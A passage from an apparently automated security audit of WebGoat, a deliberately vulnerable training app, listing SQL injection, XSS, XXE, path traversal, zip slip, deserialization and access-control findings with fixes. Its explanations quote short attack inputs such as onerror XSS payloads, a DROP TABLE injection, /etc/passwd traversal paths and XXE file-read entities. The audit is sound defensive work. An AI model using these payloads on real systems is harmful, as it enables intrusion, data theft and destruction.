- **Explanation**: User-supplied `username` is converted into HTML (`\n` → `<br/>`) and reflected back in the response `output` without output encoding. The only filter is a blocklist for the literal strings `<p>` and `<div>`, which is trivially bypassed (e.g. `<P>`, `<p >`, `<img src=x onerror=alert(1)>`, `<script>` variants, or case/whitespace tricks). An attacker can inject arbitrary HTML/JavaScript (e.g. `<br/><img src=x onerror=...>admin`) that executes in the browser of a user viewing the result, since the response is rendered as HTML by the client. The filter should be removed and the value output-encoded client-side, or sanitized with a proper allowlist.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable salt (unsalted-fast-hash design)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are hashed with a single unsalted-per-user, fast SHA-256 digest using a static salt. If the hash (or the underlying password store) is exposed, attackers can brute-force passwords cheaply with precomputed/rainbow-table attacks since the salt is shared and predictable. A memory-hard KDF (bcrypt/Argon2/PBKDF2 with per-user salt) should be used. Additionally, the hash of every user's password is exposed to admins via `getUserHash()` in a display object, unnecessarily widening exposure of credential material.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

This file is a lesson definition class for WebGoat (a deliberately vulnerable training application). The hardcoded salt constants (`PASSWORD_SALT_SIMPLE`, `PASSWORD_SALT_ADMIN`) are intentionally named "DeliberatelyInsecure" and exist as part of the lesson's teaching material, not as production secrets. There is no injection, access control, authentication, or other exploitable weakness in the code shown.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken access control: user listing endpoint lacks authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: Unlike `usersFixed` (line 65), which checks `currentUser.isAdmin()`, both `listUsers` and `usersService` return all users to any authenticated (or possibly unauthenticated) caller with no role check. An attacker can enumerate all accounts and obtain their password hashes salted with the known `PASSWORD_SALT_SIMPLE`, enabling offline cracking and account takeover.

### [HIGH] Missing authorization on user creation allows privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-88`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
```
- **Explanation**: `addUser` performs no authorization check and binds the full `User` object directly from the request body (mass assignment). Any user can POST to the admin-only path `access-control/users-admin-fix` or the regular path and create a user with `admin=true` (or modify/overwrite an existing user via save), gaining admin privileges. The commented-out DELETE method (line 90-92) confirms authorization was intended but never implemented.

### [MEDIUM] Password hashes exposed in user listing responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43,57`
- **CWE**: CWE-200
- **Evidence**:
```
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
.map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
```
- **Explanation**: `DisplayUser` is constructed with the password salt/hash material and serialized directly to JSON responses. Combined with the missing access control above, this leaks credential material (hash + salt) for every user, enabling offline password cracking.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation, allowing an attacker to craft links like `/OpenRedirect/realRedirect?url=https://evil.example.com` that cause the server to issue a 302 redirect to an arbitrary external site. This enables phishing attacks that appear to originate from the trusted application domain, and can be abused for OAuth/token-leak redirect flows or to bypass URL allowlists in downstream consumers.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in File Upload via Unsanitized Filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter, supplied by the client, is used directly as the target filename without any canonicalization or validation. An attacker can supply a value like `../../../../../etc/passwd` (or `..\..\..\secret.jpg` on Windows) to write arbitrary files outside the intended upload directory, with attacker-controlled content (the uploaded file bytes). This allows overwriting arbitrary files writable by the application process, potentially leading to remote code execution (e.g., overwriting configuration, cron jobs, or webshell deployment depending on the environment). The `attemptWasMade` check only detects traversal *after* the file has already been written, so it does not prevent exploitation.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization (blacklist filter bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a naive blacklist that removes the literal string `"../"` from the user-supplied `fullName`. This is trivially bypassable: a single replacement pass means inputs like `"....//"` or `".//./"` collapse back into `"../"` after the filter runs (e.g. `....//....//etc/passwd` → `../../../etc/passwd`). On Windows or if the base handler also splits on separators, `"..\\"` may also apply. An attacker can therefore control the destination path of the uploaded file and write arbitrary files outside the intended profile directory (e.g. overwriting configuration, cron files, or JSP/webshell locations), leading to remote code execution depending on where the file lands. Sanitization should instead canonicalize the path and verify it remains within the intended base directory, or generate the filename server-side.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal / arbitrary file read via `id` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:99-106`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
  return ResponseEntity.ok()
      .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
      .body(FileCopyUtils.copyToByteArray(catPicture));
}
```
- **Explanation**: The blacklist check operates on the raw query string, but `request.getParameter("id")` returns the URL-decoded value. An attacker can send `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret.jpg` (or any encoded `../` sequence) so the raw query string contains neither `..` nor `/`, while the decoded `id` resolves to `../path-traversal-secret.jpg` relative to `catPicturesDirectory`. The file contents are then returned in the response body, allowing arbitrary file reads outside the intended directory (e.g., traversal to read the secret file, and potentially other readable files on the server). The filename check on line 103 does not prevent this — it actually serves the secret file's contents directly when the traversal reaches it.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — arbitrary file write via unvalidated zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name is used directly to build the destination path without validation or canonicalization. An attacker uploads a zip containing an entry named `../../../../../../etc/cron.d/evil` (or e.g. `../../.ssh/authorized_keys`, or a `.jsp`/`.sh` file in a web-served directory). `new File(dir, name)` resolves `..` segments, so `Files.copy` writes attacker-controlled content to arbitrary locations on the server filesystem with the server's privileges, overwriting existing files (`REPLACE_EXISTING`). This can lead to remote code execution or full server compromise.

### [MEDIUM] Path traversal in uploaded zip filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and may contain path segments (e.g. `../../evil.zip`). Resolving it against the temp directory and writing bytes there allows writing files outside the temp directory, overwriting arbitrary files writable by the application user.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Forgeable authentication cookie using reversible encoding without integrity protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-103`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
        cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
        return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
            return success(this).build();
        }
```
- **Explanation**: The session cookie `spoof_auth` is validated solely by decoding it with `EncDec.decode()` and checking whether the resulting username exists in the user map. The cookie carries no cryptographic signature or MAC, and `EncDec` is a reversible, deterministic encoder (not an encryption scheme with a secret key). An attacker who logs in as any known user (e.g., `webgoat`/`webgoat`, credentials hardcoded at line 37) receives a validly encoded cookie, can decode it to learn the encoding scheme, re-encode the value for user `tom`, and replay it to authenticate as `tom` without knowing his password. This is a complete authentication bypass via cookie forgery (impersonation of an arbitrary user).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie value protected only by reversible encoding, not cryptography
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```java
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "protected" value is merely lowercased, reversed, hex-encoded, and Base64-encoded — all fully reversible transformations with no key. The per-application-startup `SALT` (line 16) is appended and stripped but never used as a cryptographic key; an attacker who captures one cookie value can trivially decode it (Base64 → hex → reverse) and forge arbitrary values, since the transformation is deterministic and keyless. Any integrity or authenticity guarantee this encoding is meant to provide for the cookie is nonexistent, enabling cookie spoofing/tampering. A MAC (e.g., HMAC) or authenticated encryption should be used instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed with `Statement.executeQuery()`. An attacker can inject arbitrary SQL (e.g., `Smith' UNION SELECT ... --` or stacked/boolean payloads) to read any table in the database, such as `user_system_data` containing passwords and cookies, or to extract/modify data depending on driver capabilities. The `unionQueryChecker` only detects UNION usage for lesson feedback and does not sanitize or block anything. The fix is to use a `PreparedStatement` with a bound parameter. (Note: this is an intentionally vulnerable WebGoat lesson endpoint; the injection is real and exploitable by any authenticated user of the application.)

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The unvalidated `action_string` request parameter is concatenated directly into the SQL query and executed with a `Statement`. An attacker can inject arbitrary SQL (e.g., `%' OR 1=1 --` to dump all rows, or `'; DROP TABLE access_log --` to destroy the table, which this lesson's success condition actually rewards). Impact: data exfiltration, data destruction, and potential database compromise. Fix: use a `PreparedStatement` with a bound parameter (and note that LIKE wildcards in user input should be escaped).

### [LOW] Reflected exception message in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82`
- **CWE**: CWE-209
- **Evidence**:
```
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: Raw `SQLException.getMessage()` (and `Exception.getMessage()` at line 91) is reflected into the response without encoding. Depending on the driver, attacker-controlled fragments of the injected query may appear in the message, enabling reflected XSS in the WebGoat UI and leaking internal database details (error-based information disclosure). Fix: HTML-encode output and use generic error messages.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL query instead of being bound as a second parameter. An attacker can supply e.g. `userid=1 OR 1=1` (or use UNION/stacked payloads depending on driver) to bypass the `Login_Count`/`userid` filters and dump arbitrary rows of `user_data`, including other users' credentials. Even though a `PreparedStatement` is used, only `Login_Count` is parameterized; the injection point remains fully attacker-controlled.

### [MEDIUM] Reflected XSS via unescaped user input echoed in responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "Could not parse: "
        + login_count
        + " to a number"
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` (and the query string containing the raw `userid`) is returned in the HTTP response without HTML encoding. An attacker can craft a link with `login_count=<script>alert(document.cookie)</script>` (or a payload in `userid` reflected at lines 82/90/97/104/114); when a victim opens it, the script executes in the context of the WebGoat session, enabling session theft or CSRF against the application.

### [LOW] Verbose error messages disclose SQL exception details
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(
        sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: Raw `SQLException` messages (and exception messages at line 112) are returned to the client, revealing database type, table/column names, and query structure. This assists attackers in crafting targeted SQL injection payloads and fingerprinting the backend.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: `name` and `auth_tan` come directly from the HTTP request (`@RequestParam`) and are concatenated into the SQL query executed with `Statement.executeQuery`. An attacker can break out of the string literal (e.g. `name=' OR '1'='1`) to bypass authentication conditions, dump all employee rows, or use UNION/stacked payloads to extract arbitrary data from the database. Even though this is a training lesson, the endpoint is a live, unauthenticated-input SQL injection sink in the running application; a `PreparedStatement` with bound parameters should be used.

### [HIGH] Second-order SQL injection in logging function
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131-142`
- **CWE**: CWE-89
- **Evidence**:
```java
public static void log(Connection connection, String action) {
  action = action.replace('\'', '"');
  ...
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
  ...
  statement.executeUpdate(logQuery);
```
- **Explanation**: The attacker-controlled query string is inserted into an `INSERT` built by concatenation. The naive `replace('\'', '"')` sanitizer is insufficient: a payload ending in a backslash (`\`) escapes the closing quote produced by the replacement, e.g. `name = ' OR 1=1\` becomes `... last_name = '" OR 1=1"' ...` allowing the attacker to inject arbitrary SQL into the `access_log` table (data tampering, stacked statements depending on driver configuration). Parameterized statements are required.

### [MEDIUM] Reflected XSS via database values and SQL error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118` (also lines 89, 95)
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
...
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: Database column values and JDBC exception messages are concatenated into HTML returned in the `AttackResult` output without encoding. An attacker who can inject rows (via the SQL injection above) or trigger a `SQLException` whose message echoes their input can store/reflect `<script>` payloads that execute in the browser of any user viewing the lesson output. Use HTML escaping (e.g. OWASP `Encoder.forHtml`) on all output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed via `statement.execute()`. An attacker can inject arbitrary SQL (e.g., `name='; UPDATE employees SET salary=999999 WHERE auth_tan='3SL99A'--`), allowing data exfiltration, modification, or deletion in the application database. The reflected `e.getMessage()` in the catch block (line 87) also leaks database error details to the attacker, aiding exploitation.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization of untrusted XML via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The controller deserializes a fully attacker-controlled request parameter (`payload`) with a default-configured XStream instance. XStream without a security framework / type allow-list enables arbitrary object instantiation during deserialization, which is the well-known RCE gadget technique (CVE-2013-7285, referenced in the code's own comment at lines 49–50). An attacker can submit a crafted XML payload (e.g., a `dynamic-proxy` or `ProcessBuilder`/`EventHandler` gadget chain) to execute arbitrary code on the server. The string sanitization at lines 34–40 only strips whitespace/`+` characters and does not restrict deserializable types, so it provides no protection. Impact: unauthenticated remote code execution (subject to endpoint authentication) and full server compromise.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS — unsanitized user input echoed into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML string that is returned in the endpoint's response body (`@GetMapping("/CrossSiteScripting/attack5a")` with `@ResponseBody`). No HTML encoding or output sanitization is applied, so an attacker can inject arbitrary markup/JavaScript (e.g. `field1=<img src=x onerror=alert(document.cookie)>`, which also bypasses the `XSS_PATTERN` check that only looks for `<script>alert(...)</script>`). Any victim who follows a crafted link executes the payload in the context of the WebGoat origin, enabling session/cookie theft or actions under the victim's session. (Note: this is an intentionally vulnerable lesson endpoint, but the sink is a genuine reflected XSS as written.)

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The raw, attacker-controlled request body (`commentStr`) is passed directly to XML parsing with external entity processing enabled (the `false` flag in `CommentsCache.parseXml` indicates DTDs/external entities are not disabled). An attacker can submit a crafted XML comment containing an external entity (e.g., `<!ENTITY xxe SYSTEM "file://.../XXE/<user>/secret.txt">`) to read arbitrary local files (the per-user `secret.txt`, configuration files with credentials, etc.) — a blind XXE whose contents can be exfiltrated to an attacker-controlled server (WebWolf) via an external DTD. Impact: local file disclosure and potential SSRF from the server. Note: this is intentional lesson code in WebGoat, but the XXE sink is real and exploitable as shown.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when `securityEnabled` is false
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The XML parser hardening is applied only conditionally, based on a caller-supplied boolean. When `securityEnabled` is `false` (the "TODO fix me disabled for now" path), the `XMLInputFactory` is left with default settings, so a user-supplied XML comment body containing a DOCTYPE with external entities (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) is resolved during unmarshalling. This allows local file disclosure, SSRF to internal hosts, and (depending on the parser) denial of service via entity expansion ("billion laughs"). Even in the "secure" path, only external DTD/Schema access is disabled — general entity resolution is not explicitly disabled (`SUPPORT_DTD` is not set to false), so the protection is incomplete. The parser must be hardened unconditionally: set `XMLInputFactory.SUPPORT_DTD=false` and the `ACCESS_EXTERNAL_*` properties regardless of the flag.

### [MEDIUM] Any user can reset the global comment store (broken access control / DoS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:97-101`
- **CWE**: CWE-284
- **Evidence**:
```java
  public void reset(WebGoatUser user) {
    comments.clear();
    userComments.remove(user);
    initDefaultComments();
  }
```
- **Explanation**: `reset()` clears the shared, singleton `comments` list that is visible to all users, not just the comments belonging to the invoking `user`. Any authenticated user calling this method wipes all other users' globally visible comments and restores defaults, destroying other users' data (integrity violation / denial of service). The method should only remove the per-user entry (`userComments.remove(user)`) and never mutate the global state based on a single user's request.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection in XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML in the request body and parses it with external entity processing enabled (the `false` flag passed to `parseXml` disables secure/XXE-safe processing). An attacker can submit a crafted XML document with a DOCTYPE declaring external entities (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read arbitrary local files, perform SSRF against internal services, or cause denial of service via entity expansion ("billion laughs"). The parsed entity content is reflected back through the comment text, enabling direct file disclosure. This is the vulnerability the lesson is designed to teach, but in this code it is a real, exploitable XXE.

### [LOW] Verbose exception stack trace returned in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: Full stack traces from XML parsing failures are included in the response output, leaking internal implementation details (class names, file paths, library versions) that help attackers fingerprint the application and refine injection payloads.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled raw XML body (`@RequestBody String commentStr`) and parses it with external entity processing enabled (the `false` flag disables secure/disallowing DTD processing, as confirmed by the lesson's own sample DTD at lines 83–88 referencing `file:` and `http:` entities). An attacker can POST a document containing external entities to read arbitrary local files (e.g. `file:///etc/passwd`, the `secret.txt` referenced in the DTD) or perform blind SSRF / out-of-band data exfiltration via `http://` entities. The parsed entity content is then stored via `comments.addComment(...)` and reflected back, enabling file disclosure. Note: this is an intentionally vulnerable WebGoat lesson endpoint, but the XXE is fully exploitable as written.

### [LOW] Verbose exception stack trace returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Full stack traces (including internal class names, file paths, and parser errors that may echo parts of attacker-supplied XML or local file fragments) are returned in the HTTP response, aiding attackers in fingerprinting the application and refining XXE/injection payloads.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via unsanitized upload filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is attacker-controlled (the filename in the multipart request) and is resolved directly against the user's directory without any normalization or filename sanitization. A filename like `../../../../etc/cron.d/evil` (or `..\..\..\` on Windows) escapes the per-user upload directory, allowing an authenticated attacker to write arbitrary files anywhere the process can write — overwriting application files, configuration, or dropping files into executable locations. Additionally, `Files.deleteIfExists` means the traversal can be used to delete arbitrary files. The filename should be sanitized (e.g., `Paths.get(filename).getFileName()` plus rejection of `..` sequences) before use.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Unauthenticated exposure of user-uploaded files via static resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The entire filesystem directory configured via `webwolf.fileserver.location` is mapped as a static resource location under `/files/**`. Static resource handlers bypass application-level authorization (the `UserInterceptor` does not scope per-file ownership), so any file uploaded by one user (in WebWolf this includes files such as stolen session cookies / mail / uploaded payloads) can be downloaded by any other user or an unauthenticated attacker who knows or guesses the filename. This leaks sensitive user data and enables cross-user access to uploaded content.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing, so user passwords are stored and verified in plaintext. Any database read access (SQL injection elsewhere, backup leak, logs) directly exposes all user credentials, and the same passwords are often reused elsewhere. Impact: full credential compromise of all WebWolf users.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing authenticated endpoint (e.g., POST `/files`, `/requests`, password reset flows) can be triggered cross-site against a logged-in victim via a crafted page, since session cookies are sent automatically. Impact: attacker can perform actions as the victim (e.g., uploading files, changing data).

### [MEDIUM] Unauthenticated file upload and retrieval endpoints
- **File`: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anyone can POST files to `/files` and read any uploaded file via GET `/files/**` and `/fileupload/**` without authentication. This turns WebWolf into an open file drop: attackers can host malicious content (phishing payloads served from the trusted domain), enumerate/download other users' uploaded files (including password-reset tokens if stored there), and abuse storage. Impact: abuse as anonymous file host and disclosure of other users' data.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Actuator endpoints expose environment and configuration (potential secret disclosure)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
